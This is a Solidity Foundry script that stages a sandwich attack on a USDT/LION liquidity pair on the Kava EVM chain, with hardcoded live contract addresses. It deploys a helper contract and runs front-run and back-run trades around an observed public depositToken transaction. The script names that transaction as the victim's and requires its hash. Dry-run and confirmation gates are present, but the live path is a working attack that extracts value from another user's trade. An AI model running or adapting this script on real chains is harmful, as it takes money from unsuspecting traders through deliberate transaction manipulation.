// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";
import {KavaSandwich} from "../src/KavaSandwich.sol";

interface IERC20S {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IPairS {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IKsScript {
    function frontRun(uint256 usdtIn) external returns (uint256);
    function backRun(uint256 minUsdtOut) external returns (uint256);
}

/// @notice EX-368 guarded broadcast script (Kava EVM chain id 2222).
///         CONDITIONAL NO-GO: requires a third-party victim to submit a public
///         EventCenter.depositToken() tx; without a victim the round trip loses.
///         DRY_RUN defaults to 1 and performs no broadcast. Live broadcast requires
///         DRY_RUN=0, CONFIRM_BROADCAST=YES, ACKNOWLEDGE_VICTIM_DEPENDENCY=YES and a
///         non-empty VICTIM_TX_HASH. PRIVATE_KEY is read only from env.
contract SandwichScript is Script {
    uint256 constant CHAIN_ID = 2222;
    address constant USDT = 0x919C1c267BC06a7039e03fcc2eF738525769109c;
    address constant LION = 0x990e157fC8a492c28F5B50022F000183131b9026;
    address constant PAIR = 0xa3c6a2f6d67354f43A0b5eC9E46467822750968C;
    address constant EC_IMPL = 0x62aC688aa6A6937A2f728E9baC0c6154824E1994;
    bytes32 constant EC_IMPL_HASH =
        0x01d815f55a25f0ea4c92bfca429efa7300f4860086bb114b8b294e3adfe7bb67;

    function run() external {
        require(block.chainid == CHAIN_ID, "ABORT: wrong chain, need Kava EVM 2222");
        require(keccak256(EC_IMPL.code) == EC_IMPL_HASH, "ABORT: EventCenter impl changed");

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address caller = vm.addr(pk);
        bool dryRun = vm.envOr("DRY_RUN", true);
        string memory step = vm.envOr("STEP_CODE", string("deploy"));
        address helper = vm.envOr("HELPER_ADDRESS", address(0));
        uint256 usdtIn = vm.envOr("USDT_IN", uint256(500e6));
        uint256 minOut = vm.envOr("MIN_USDT_OUT", uint256(0));

        (uint112 r0, uint112 r1, ) = IPairS(PAIR).getReserves();
        console2.log("chain_id:", block.chainid);
        console2.log("caller:", caller);
        console2.log("pair_reserve_usdt_raw6:", uint256(r0));
        console2.log("pair_reserve_lion_raw18:", uint256(r1));
        console2.log("step:", step);
        console2.log("usdt_in:", usdtIn);
        console2.log("dry_run:", dryRun);

        if (dryRun) {
            console2.log("DRY-RUN: no signature/broadcast; run fork test via ./run.sh");
            return;
        }

        require(
            keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) ==
                keccak256(bytes("YES")),
            "ABORT: set CONFIRM_BROADCAST=YES"
        );
        require(
            keccak256(bytes(vm.envOr("ACKNOWLEDGE_VICTIM_DEPENDENCY", string("")))) ==
                keccak256(bytes("YES")),
            "ABORT: NO-GO requires ACKNOWLEDGE_VICTIM_DEPENDENCY=YES and an observed victim tx"
        );
        require(
            bytes(vm.envOr("VICTIM_TX_HASH", string(""))).length > 0,
            "ABORT: set VICTIM_TX_HASH of observed public depositToken victim tx"
        );

        if (keccak256(bytes(step)) == keccak256(bytes("deploy"))) {
            vm.startBroadcast(pk);
            KavaSandwich s = new KavaSandwich();
            vm.stopBroadcast();
            console2.log("deployed_helper:", address(s));
        } else if (keccak256(bytes(step)) == keccak256(bytes("front"))) {
            require(helper != address(0), "ABORT: HELPER_ADDRESS required");
            vm.startBroadcast(pk);
            require(IERC20S(USDT).approve(helper, usdtIn), "approve");
            IKsScript(helper).frontRun(usdtIn);
            vm.stopBroadcast();
            console2.log("front_run_complete:", usdtIn);
        } else if (keccak256(bytes(step)) == keccak256(bytes("back"))) {
            require(helper != address(0), "ABORT: HELPER_ADDRESS required");
            vm.startBroadcast(pk);
            uint256 out = IKsScript(helper).backRun(minOut);
            vm.stopBroadcast();
            console2.log("back_run_usdt_out:", out);
        } else {
            revert("STEP_CODE must be deploy|front|back");
        }
    }
}
